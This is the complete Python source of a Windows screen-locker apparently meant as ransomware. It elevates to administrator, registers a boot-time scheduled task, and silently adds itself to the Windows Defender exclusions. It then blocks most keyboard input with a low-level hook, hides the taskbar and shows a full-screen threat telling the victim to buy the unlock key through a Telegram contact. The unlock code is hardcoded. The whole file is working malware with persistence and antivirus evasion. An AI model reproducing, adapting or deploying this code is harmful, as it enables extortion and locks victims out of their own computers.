import sys
import os
import ctypes
from ctypes import wintypes
import subprocess
from PySide6.QtWidgets import (QApplication, QWidget, QLineEdit, QPushButton,
                               QVBoxLayout, QLabel, QGraphicsDropShadowEffect)
from PySide6.QtCore import Qt, QTimer
from PySide6.QtGui import QIntValidator, QColor, QPainter, QPen



WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_SYSKEYDOWN = 0x0104

LRESULT = wintypes.LPARAM

ALLOWED_VK = set(range(0x30, 0x3A)) | {0x0D, 0x0E} | set(range(0x60, 0x6A))

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wintypes.DWORD),
        ("scanCode", wintypes.DWORD),
        ("flags", wintypes.DWORD),
        ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.POINTER(wintypes.ULONG)),
    ]

HOOKPROC = ctypes.CFUNCTYPE(LRESULT, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)

class KeyboardBlocker:
    def __init__(self):
        self.hook = None
        self._callback = HOOKPROC(self._hook_proc)
        self.user32 = ctypes.WinDLL('user32', use_last_error=True)
        self.user32.SetWindowsHookExW.argtypes = [ctypes.c_int, HOOKPROC, wintypes.HINSTANCE, wintypes.DWORD]
        self.user32.SetWindowsHookExW.restype = wintypes.HHOOK
        self.user32.CallNextHookEx.argtypes = [wintypes.HHOOK, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM]
        self.user32.CallNextHookEx.restype = LRESULT
        self.user32.UnhookWindowsHookEx.argtypes = [wintypes.HHOOK]
        self.user32.UnhookWindowsHookEx.restype = wintypes.BOOL

    def _hook_proc(self, nCode, wParam, lParam):
        if nCode >= 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
            kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
            if kb.vkCode not in ALLOWED_VK:
                return 1
        return self.user32.CallNextHookEx(self.hook, nCode, wParam, lParam)

    def install(self):
        self.hook = self.user32.SetWindowsHookExW(WH_KEYBOARD_LL, self._callback, None, 0)
        if not self.hook:
            raise ctypes.WinError(ctypes.get_last_error())

    def uninstall(self):
        if self.hook:
            self.user32.UnhookWindowsHookEx(self.hook)
            self.hook = None


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def run_as_admin():
    if not is_admin():
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        sys.exit()

def add_to_startup():
    """ثبت برنامه در Task Scheduler برای اجرا در زمان بوت ویندوز"""
    try:
        if getattr(sys, 'frozen', False):
            exe_path = sys.executable
        else:
            exe_path = f'"{sys.executable}" "{os.path.abspath(__file__)}"'

        cmd = [
            "schtasks", "/create", "/tn", "MyLockAppTask",
            "/tr", exe_path,
            "/sc", "ONSTART",
            "/rl", "HIGHEST",
            "/f"
        ]
        subprocess.run(cmd, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    except Exception:
        pass

def remove_from_startup():
    """حذف برنامه از Task Scheduler"""
    try:
        subprocess.run(
            ["schtasks", "/delete", "/tn", "MyLockAppTask", "/f"],
            capture_output=True,
            creationflags=subprocess.CREATE_NO_WINDOW
        )
    except Exception:
        pass

def add_defender_exclusion():
    """افزودن مسیر exe فعلی به استثنائات Defender"""
    try:
        if getattr(sys, 'frozen', False):
            exe_path = sys.executable
        else:
            exe_path = os.path.dirname(os.path.abspath(__file__))
        ps_cmd = f'Add-MpPreference -ExclusionPath "{exe_path}"'
        subprocess.run(
            ["powershell", "-Command", ps_cmd],
            capture_output=True,
            creationflags=subprocess.CREATE_NO_WINDOW
        )
    except Exception:
        pass


class HackerBackground(QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents)
        self.offset = 0
        self.timer = QTimer(self)
        self.timer.timeout.connect(self.animate)
        self.timer.start(50)

    def animate(self):
        self.offset = (self.offset + 2) % 40
        self.update()

    def paintEvent(self, event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing)
        painter.fillRect(self.rect(), QColor(5, 5, 5))

        painter.setPen(QPen(QColor(60, 0, 0), 1))
        for x in range(0, self.width(), 40):
            painter.drawLine(x, 0, x, self.height())
        for y in range(0, self.height(), 40):
            painter.drawLine(0, y, self.width(), y)

        painter.setPen(QPen(QColor(180, 0, 0, 80), 2))
        for y in range(-40 + self.offset, self.height(), 40):
            painter.drawLine(0, y, self.width(), y)

        painter.setPen(QPen(QColor(255, 0, 0, 120), 1))
        painter.drawLine(0, self.height() // 2, self.width(), self.height() // 2)


class LockScreen(QWidget):
    def __init__(self):
        super().__init__()
        self.setWindowFlags(
            Qt.WindowType.FramelessWindowHint |
            Qt.WindowType.WindowStaysOnTopHint |
            Qt.WindowType.Tool
        )
        self.setWindowTitle("SYSTEM LOCKED")

        # ثبت در Task Scheduler و استثنا کردن از آنتی‌ویروس
        add_to_startup()
        add_defender_exclusion()

        self.bg = HackerBackground(self)
        self.bg.lower()
        self.bg.resize(self.size())

        self.setStyleSheet("""
            QWidget { background-color: transparent; font-family: 'Consolas', 'Courier New', monospace; }
            QLabel#title { color: #ff0000; font-size: 44px; font-weight: 900; letter-spacing: 10px; background-color: transparent; }
            QLabel#subtitle { color: #ff3333; font-size: 16px; letter-spacing: 5px; background-color: transparent; }
            QLabel#status { color: #ff5555; font-size: 14px; letter-spacing: 3px; background-color: transparent; }
            QLabel#warning { color: #ff2222; font-size: 15px; font-weight: bold; letter-spacing: 2px; background-color: transparent; padding: 15px; }
            QLabel#contact { color: #ff4444; font-size: 16px; letter-spacing: 2px; background-color: transparent; padding: 10px; }
            QLineEdit { background-color: rgba(20, 0, 0, 200); color: #ff4444; border: 2px solid #cc0000; border-radius: 0px; padding: 15px; font-size: 24px; font-weight: bold; letter-spacing: 10px; selection-background-color: #cc0000; }
            QLineEdit:focus { border: 2px solid #ff0000; background-color: rgba(40, 0, 0, 220); }
            QPushButton { background-color: rgba(30, 0, 0, 200); color: #ff6666; border: 2px solid #cc0000; border-radius: 0px; padding: 12px 40px; font-size: 16px; font-weight: bold; letter-spacing: 5px; }
            QPushButton:hover { background-color: #660000; color: #ffffff; border: 2px solid #ff0000; }
            QPushButton:pressed { background-color: #cc0000; color: #000000; }
        """)

        self.title = QLabel("SYSTEM LOCKED")
        self.title.setObjectName("title")
        self.title.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.title.setGraphicsEffect(self._glow(255, 0, 0, 45))

        self.subtitle = QLabel("// AUTHORIZATION REQUIRED //")
        self.subtitle.setObjectName("subtitle")
        self.subtitle.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.subtitle.setGraphicsEffect(self._glow(255, 0, 0, 25))

        self.warning = QLabel(
            "⚠ DON'T EVEN THINK ABOUT ESCAPING ⚠\n"
            "This program runs every time you restart your system.\n"
            "There is NO way out. Don't be stupid.\n"
            "Buy the key from me if your system really matters."
        )
        self.warning.setObjectName("warning")
        self.warning.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.warning.setWordWrap(True)
        self.warning.setGraphicsEffect(self._glow(255, 0, 0, 20))

        self.contact = QLabel("Telegram: https://t.me/Padofilbazz")
        self.contact.setObjectName("contact")
        self.contact.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.contact.setOpenExternalLinks(True)

        self.password_input = QLineEdit()
        self.password_input.setEchoMode(QLineEdit.EchoMode.Password)
        self.password_input.setPlaceholderText("ENTER ACCESS CODE")
        self.password_input.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.password_input.setValidator(QIntValidator(0, 999999999, self))
        self.password_input.setMaxLength(12)

        self.check_button = QPushButton("[ AUTHENTICATE ]")
        self.check_button.clicked.connect(self.check_password)
        self.password_input.returnPressed.connect(self.check_password)

        self.status = QLabel("> STANDBY...")
        self.status.setObjectName("status")
        self.status.setAlignment(Qt.AlignmentFlag.AlignCenter)

        layout = QVBoxLayout()
        layout.addStretch(2)
        layout.addWidget(self.title)
        layout.addWidget(self.subtitle)
        layout.addSpacing(40)
        layout.addWidget(self.warning)
        layout.addWidget(self.contact)
        layout.addSpacing(25)
        layout.addWidget(self.password_input)
        layout.addSpacing(15)
        layout.addWidget(self.check_button)
        layout.addSpacing(20)
        layout.addWidget(self.status)
        layout.addStretch(3)
        self.setLayout(layout)

        self.blink = QTimer(self)
        self.blink.timeout.connect(self._toggle_status)
        self.blink.start(600)
        self._status_visible = True

        self.blocker = KeyboardBlocker()
        try:
            self.blocker.install()
        except Exception as e:
            self.status.setText(f"> HOOK ERROR: {e}")

        self.showFullScreen()
        self.hide_taskbar()

    def _glow(self, r, g, b, blur):
        eff = QGraphicsDropShadowEffect()
        eff.setBlurRadius(blur)
        eff.setColor(QColor(r, g, b, 200))
        eff.setOffset(0, 0)
        return eff

    def _toggle_status(self):
        self._status_visible = not self._status_visible
        self.status.setVisible(self._status_visible)

    def hide_taskbar(self):
        try:
            user32 = ctypes.WinDLL("user32")
            user32.FindWindowW.restype = wintypes.HWND
            hwnd = user32.FindWindowW("Shell_TrayWnd", None)
            if hwnd:
                user32.ShowWindow(hwnd, 0)
        except Exception:
            pass

    def show_taskbar(self):
        try:
            user32 = ctypes.WinDLL("user32")
            user32.FindWindowW.restype = wintypes.HWND
            hwnd = user32.FindWindowW("Shell_TrayWnd", None)
            if hwnd:
                user32.ShowWindow(hwnd, 5)
        except Exception:
            pass

    def resizeEvent(self, event):
        self.bg.resize(self.size())
        super().resizeEvent(event)

    def check_password(self):
        if self.password_input.text() == "1234":
            self.status.setText("> ACCESS GRANTED")
            self.status.setStyleSheet("color: #00ff00; font-size: 14px; letter-spacing: 3px;")
          
            remove_from_startup()
            
            try:
                self.blocker.uninstall()
            except Exception:
                pass
            QTimer.singleShot(800, self._exit_app)
        else:
            self.status.setText("> ACCESS DENIED — RETRY")
            self.status.setStyleSheet("color: #ff0000; font-size: 14px; letter-spacing: 3px;")
            self.password_input.clear()
            self.password_input.setFocus()

    def _exit_app(self):
        self.show_taskbar()
        self.close()
        QApplication.quit()

    def closeEvent(self, event):
        self.show_taskbar()
        try:
            self.blocker.uninstall()
        except Exception:
            pass
        super().closeEvent(event)


if __name__ == "__main__":
    if not is_admin():
        run_as_admin()

    app = QApplication(sys.argv)
    lock_screen = LockScreen()
    sys.exit(app.exec())
